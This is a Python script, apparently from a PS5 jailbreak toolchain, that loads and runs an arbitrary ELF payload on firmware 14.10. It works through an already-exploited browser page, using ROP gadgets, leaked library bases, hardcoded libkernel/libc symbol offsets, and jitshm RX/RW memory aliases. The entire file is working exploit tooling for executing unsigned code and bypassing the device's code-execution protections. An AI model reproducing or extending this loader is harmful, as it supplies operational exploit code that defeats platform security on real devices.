# -*- coding: utf-8 -*-
# fulljit.py — 2026-12-19: full ELF64 PIE loader for PS5 14.10 through jitshm, ported from probe757's loader algorithm.
#   * parses ET_DYN/ET_EXEC ELF64, multiple PT_LOADs, BSS, PT_DYNAMIC
#   * maps a fresh jitshm object (size rounded up to 0x4000) RWX via RX + RW aliases
#   * applies R_X86_64_RELATIVE (8), R_X86_64_64 (1), R_X86_64_GLOB_DAT (6), R_X86_64_JUMP_SLOT (7)
#   * resolves imports from the 14.00/14.10-shared libkernel/libc NID/RVA table (libk = errno_fn-0xf890, libc = strerror-0x7b5a0)
#   * writes the image to the RW alias in <=0x4000-byte jobs and calls entry in a helper thread with the hb_ctx proof context
# Usage: fulljit.py ELF [--no-call] [--ctx-offset 0x18] [--notify]
import json, struct, sys, time
sys.path.insert(0, '/tmp/v19/work')
sys.path.insert(0, '/tmp/v19/merge')
import fdlib as L
import kwalk
import fd12

GETPID = 20
THR_CREATE = 430
JIT_CREATE, JIT_ALIAS, MMAP, MUNMAP, CLOSE = 533, 534, 477, 73, 6
MAGIC = 0x1337cafebeef0001

# P756_SYMS: name -> (library 0=libkernel 1=libc, RVA); same libkernel build/offsets on 14.10.
SYMS = {
    '__error': (0, 0xf890), 'close': (0, 0x27650), 'execve': (0, 0x1cc80),
    'free': (1, 0x4ef0), 'getpid': (0, 0x1ba50), 'kevent': (0, 0x1b4b0),
    'kill': (0, 0x1beb0), 'kqueue': (0, 0x1d2d0), 'malloc': (1, 0x4ee0),
    'memcpy': (1, 0x3e80), 'memset': (1, 0x14850), 'open': (0, 0x27a30),
    'printf': (1, 0x14720), 'puts': (1, 0x43250), 'realloc': (1, 0x4f10),
    'recv': (0, 0x8310), 'rfork_thread': (0, 0x1bce0),
    'sceKernelSendNotificationRequest': (0, 0x49a0), 'strcmp': (1, 0x42930),
    'strerror': (1, 0x7b5a0), 'strlen': (1, 0x4800), 'sysctl': (0, 0x7a0),
    'vsnprintf': (1, 0x5fb60), 'waitpid': (0, 0x28270),
}


def u32(b, o): return struct.unpack_from('<I', b, o)[0]
def u64(b, o): return struct.unpack_from('<Q', b, o)[0]
def put64(b, o, v): struct.pack_into('<Q', b, o, v & 0xffffffffffffffff)


def page_targets():
    v = L.js('''
var t = zkOT;
return {errno: zkOHexN(t.errno_fn), notify: zkOHexN(t.notify_fn),
        strerror: zkOHexN(t.libc_strerror), wrap: zkOHexN(t.syscall_wrapper)};
''', 'page symbol targets', 30.0)
    return {k: int(v[k], 16) for k in ('errno', 'notify', 'strerror', 'wrap')}


def write_chunked(addr, data, job_bytes=0x4000):
    for off in range(0, len(data), job_bytes):
        piece = data[off:off + job_bytes]
        wa = [['0x%x' % (addr + off + k), piece[k:k + 0x800].hex()] for k in range(0, len(piece), 0x800)]
        kwalk.real_send(dict(c=[], wa=wa), 'write %d bytes at %#x+%#x' % (len(piece), addr, off), 60.0)


def load_elf(data, path):
    assert len(data) >= 64 and data[:4] == b'\x7fELF' and data[4] == 2 and data[5] == 1
    e_type, e_machine = struct.unpack_from('<HH', data, 16)
    e_entry, e_phoff = struct.unpack_from('<QQ', data, 24)
    e_phentsize, e_phnum = struct.unpack_from('<HH', data, 54)
    assert e_type in (2, 3) and e_machine == 0x3e and e_phentsize == 56 and e_phnum >= 1
    loads, dyn_off, dyn_size = [], None, 0
    max_end = 0
    for i in range(e_phnum):
        ph = e_phoff + i * 56
        p_type, p_flags = struct.unpack_from('<II', data, ph)
        p_off, p_vaddr, p_paddr, p_filesz, p_memsz, p_align = struct.unpack_from('<QQQQQQ', data, ph + 8)
        if p_type == 1:
            assert p_off + p_filesz <= len(data) and p_filesz <= p_memsz
            loads.append((p_off, p_vaddr, p_filesz, p_memsz, p_flags))
            max_end = max(max_end, p_vaddr + p_memsz)
        elif p_type == 2:
            dyn_off, dyn_size = p_vaddr, p_filesz
    assert loads and 0 <= e_entry < max_end
    size = max(0x4000, (max_end + 0x3fff) & ~0x3fff)
    img = bytearray(size)
    for p_off, p_vaddr, p_filesz, p_memsz, _ in loads:
        assert p_vaddr + p_memsz <= size
        img[p_vaddr:p_vaddr + p_filesz] = data[p_off:p_off + p_filesz]
    print('ELF %s: %d bytes, type=%d, entry=%#x, ph=%d, loads=%d, image=%#x' % (
        path, len(data), e_type, e_entry, e_phnum, len(loads), size))
    return img, e_entry, loads, dyn_off, dyn_size


def load_dyn(img, dyn_off, dyn_size):
    tags = {}
    if dyn_off is None or not dyn_size:
        return tags
    for off in range(dyn_off, dyn_off + dyn_size, 16):
        tag, val = struct.unpack_from('<qQ', img, off)
        if tag == 0:
            break
        tags[tag] = val
    return tags


def cstr(buf, off, maxlen=256):
    end = off
    while end < len(buf) and end < off + maxlen and buf[end] != 0:
        end += 1
    return bytes(buf[off:end]).decode('latin1')


def apply_relocs(img, tags, rx, symtab_base, strtab_base, sym_map):
    applied_rel = applied_sym = other = unresolved = 0
    missing = []

    def do_table(off, size):
        nonlocal applied_rel, applied_sym, other, unresolved
        if not off or not size:
            return
        if size % 24:
            other += 1
            return
        for i in range(size // 24):
            b = off + i * 24
            if b + 24 > len(img):
                other += 1
                continue
            r_off = u64(img, b)
            r_info = u64(img, b + 8)
            r_add = struct.unpack_from('<q', img, b + 16)[0]
            rtype = r_info & 0xffffffff
            symidx = (r_info >> 32) & 0xffffffff
            if r_off + 8 > len(img):
                other += 1
                continue
            if rtype == 8:  # RELATIVE
                put64(img, r_off, rx + r_add)
                applied_rel += 1
            elif rtype in (1, 6, 7):  # 64, GLOB_DAT, JUMP_SLOT
                if not symtab_base or not strtab_base or not symidx:
                    unresolved += 1
                    continue
                symoff = symtab_base + symidx * 24
                if symoff + 4 > len(img):
                    unresolved += 1
                    continue
                name = cstr(img, strtab_base + u32(img, symoff))
                addr = sym_map.get(name)
                if addr is None:
                    unresolved += 1
                    if len(missing) < 8:
                        missing.append(name)
                    continue
                if rtype == 1:
                    put64(img, r_off, addr + r_add)
                else:
                    put64(img, r_off, addr)
                applied_sym += 1
            else:
                other += 1

    # d_ptr values in these ET_DYN images are image-relative offsets; if absolute, mask into image
    def rel(v):
        return v if v < len(img) else (v & 0xfffffff)

    rela = tags.get(7, 0)
    relasz = tags.get(8, 0)
    relaent = tags.get(9, 24) or 24
    if rela and relasz:
        # support only 24-byte entries for now (probe loader asserts this)
        assert relaent == 24, 'unsupported RELAENT %d' % relaent
        do_table(rela, relasz)
    jmprel = tags.get(23, 0)
    pltrelsz = tags.get(2, 0)
    pltrel = tags.get(20, 0)
    if jmprel and pltrelsz:
        assert pltrel == 7, 'unsupported PLTREL %d' % pltrel
        do_table(jmprel, pltrelsz)
    return applied_rel, applied_sym, other, unresolved, missing


def main():
    path = sys.argv[1]
    do_call = '--no-call' not in sys.argv
    data = open(path, 'rb').read()
    ping = kwalk.real_send('zkOPing', 'the page', 20.0)
    print('page %s, run %s' % (ping.get('tag'), ping.get('run')))
    g = L.gadgets()
    tg = page_targets()
    libk_base = tg['errno'] - 0xf890
    libc_base = tg['strerror'] - 0x7b5a0
    assert libk_base & 0xfff == 0 and libc_base & 0xfff == 0, 'unaligned bases'
    assert libk_base + 0x49a0 == tg['notify'], 'notify mismatch'
    assert libc_base + 0x7b5a0 == tg['strerror'], 'strerror mismatch'
    print('libk=%#x libc=%#x notify=%#x strerror=%#x wrap=%#x' % (
        libk_base, libc_base, tg['notify'], tg['strerror'], g['wrap']))
    sym_map = {name: (libc_base if lib else libk_base) + rva for name, (lib, rva) in SYMS.items()}
    sym_map['ext_errno'] = tg['errno']
    sym_map['ext_notify'] = tg['notify']

    img, entry_off, loads, dyn_off, dyn_size = load_elf(data, path)
    tags = load_dyn(img, dyn_off, dyn_size)
    print('dynamic tags:', {hex(k): hex(v) for k, v in sorted(tags.items())})
    # symbol table names needed for normal imports (DT_SYMTAB / DT_STRTAB are image-relative in these PIE payloads)
    symtab = tags.get(6, 0)
    strtab = tags.get(5, 0)
    # allocate jitshm mapping of the required size
    size = len(img)
    fd = int(L.call([(JIT_CREATE, [0, size, 7], 'e')], 'jitshm_create(0,%#x,7)' % size)[0][0])
    assert fd >= 0, 'jitshm_create failed: %s' % fd
    alias = int(L.call([(JIT_ALIAS, [fd, 3], 'e')], 'jitshm_alias' )[0][0])
    assert alias >= 0, 'jitshm_alias failed: %s' % alias
    r = L.call([(MMAP, [0, size, 7, 1, fd, 0], 'e'), (MMAP, [0, size, 3, 1, alias, 0], 'e')], 'mmap RX/RW')
    rx, rw = r[0]
    assert isinstance(rx, int) and rx > 0 and isinstance(rw, int) and rw > 0, 'mmap failed: %s' % (r,)
    print('jitshm fds %d/%d; rx=%#x rw=%#x size=%#x' % (fd, alias, rx, rw, size))

    # relocations use runtime rx base; first apply with rx known, then write image
    applied_rel, applied_sym, other, unresolved, missing = apply_relocs(
        img, tags, rx, symtab, strtab, sym_map)
    print('relocations: RELATIVE=%d SYM=%d other=%d unresolved=%d missing=%s' % (
        applied_rel, applied_sym, other, unresolved, missing))
    assert unresolved == 0 and other == 0, 'unresolved/other relocations'
    entry = rx + entry_off

    # write image to RW alias
    write_chunked(rw, bytes(img))
    if size <= 0x4000:
        assert L.pieces(rw, size) == bytes(img), 'image readback mismatch'
    else:
        # spot-check first and last chunks, and the data/GOT page when present
        assert L.pieces(rw, 0x800) == bytes(img[:0x800])
        assert L.pieces(rw + size - 0x800, 0x800) == bytes(img[-0x800:])
        if size > 0x8100:
            dchk = L.pieces(rw + 0x8000, 0x100)
            assert dchk == bytes(img[0x8000:0x8100]), 'data/GOT readback mismatch: %s vs %s' % (dchk.hex(), bytes(img[0x8000:0x8100]).hex())
            print('data/GOT page readback OK')
    print('image written to %#x; entry=%#x' % (rw, entry))

    if not do_call:
        print('NO_CALL_OK')
        # cleanup
        L.call([(MUNMAP, [rx, size], 'e'), (MUNMAP, [rw, size], 'e'), (CLOSE, [fd], 'e'), (CLOSE, [alias], 'e')], 'cleanup')
        return

    pid = int(L.call([(GETPID, [], None)], 'getpid')[0][0])
    R = int(kwalk.real_send(dict(c=[], mm=[0x4000]), 'the loader call room', 40.0)['ma'], 16)
    HCTX, REQ, OUT = R + 0x0000, R + 0x1000, R + 0x2000
    ctx = bytearray(0x100)
    put64(ctx, 0x00, MAGIC); put64(ctx, 0x08, OUT); put64(ctx, 0x18, g['wrap'])
    put64(ctx, 0x20, tg['notify']); put64(ctx, 0x28, REQ); put64(ctx, 0x30, pid)
    put64(ctx, 0x48, 1000); put64(ctx, 0x58, 500500)
    L.write_mem(HCTX, bytes(ctx), 'proof context')
    req = bytearray(0xc30)
    struct.pack_into('<I', req, 0x10, 0xffffffff)
    struct.pack_into('<I', req, 0x2c, 1)
    req[0x2d:0x2d + len(b'FORGE ELF SYM HOME')] = b'FORGE ELF SYM HOME'
    req[0x42d:0x42d + len(b'cxml://psnotification/tex_icon_system')] = b'cxml://psnotification/tex_icon_system'
    L.write_mem(REQ, bytes(req), 'notify request')
    L.write_mem(OUT, b'\x00' * 8, 'proof out')
    # read back the values the entry will use (these writes go through the page's pipe; never assume they landed)
    rb_ctx = L.pieces(HCTX, 0x100)
    rb_req = L.pieces(REQ, len(req))
    rb_out = L.pieces(OUT, 8)
    print('room R=%#x; ctx readback == write: %s; req == write: %s; out == 0: %s' % (
        R, rb_ctx == bytes(ctx), rb_req == bytes(req), rb_out == b'\x00' * 8))
    if rb_ctx != bytes(ctx) or rb_req != bytes(req) or rb_out != b'\x00' * 8:
        raise SystemExit('ROOM READBACK MISMATCH')
    # Execute the ELF entry synchronously on the page's main ROP chain (valid TLS/%fs for libc imports).
    js = 'var rr = await stage_second_pass([{address: %#x, args: [%#x]}], {main: true, attach: true}); return {ret: zkOHexN(rr[0])};' % (entry, HCTX)
    v = L.js(js, 'call ELF entry %#x' % entry, 60.0)
    if v.get('threw'):
        raise SystemExit('ELF entry threw: %s' % v['threw'])
    cell = int(v['ret'], 16)
    cback = L.pieces(HCTX, 0x70)
    magic_out = struct.unpack_from('<Q', cback, 0x10)[0]
    pid_ret = struct.unpack_from('<Q', cback, 0x38)[0]
    notify_ret = struct.unpack_from('<Q', cback, 0x40)[0]
    limit = struct.unpack_from('<Q', cback, 0x48)[0]
    summ = struct.unpack_from('<Q', cback, 0x50)[0]
    reloc_val = struct.unpack_from('<Q', cback, 0x60)[0]
    errno_ret = struct.unpack_from('<Q', cback, 0x68)[0]
    outval = struct.unpack('<Q', L.pieces(OUT, 8))[0]
    print('cell=%#x magic_out=%#x pid_ret=%d notify_ret=%d limit=%d sum=%d reloc_val=%#x errno_ret=%#x out=%#x' % (
        cell, magic_out, pid_ret, notify_ret, limit, summ, reloc_val, errno_ret, outval))
    ok = (cell == 0x484f4d45 and magic_out == MAGIC and pid_ret == pid and summ == 500500)
    print('FULLJIT_OK' if ok else 'FULLJIT_FAILED')
    # cleanup mapping
    L.call([(MUNMAP, [rx, size], 'e'), (MUNMAP, [rw, size], 'e'), (CLOSE, [fd], 'e'), (CLOSE, [alias], 'e')], 'cleanup')
    if not ok:
        raise SystemExit(1)
    L.alive('fulljit')


if __name__ == '__main__':
    main()
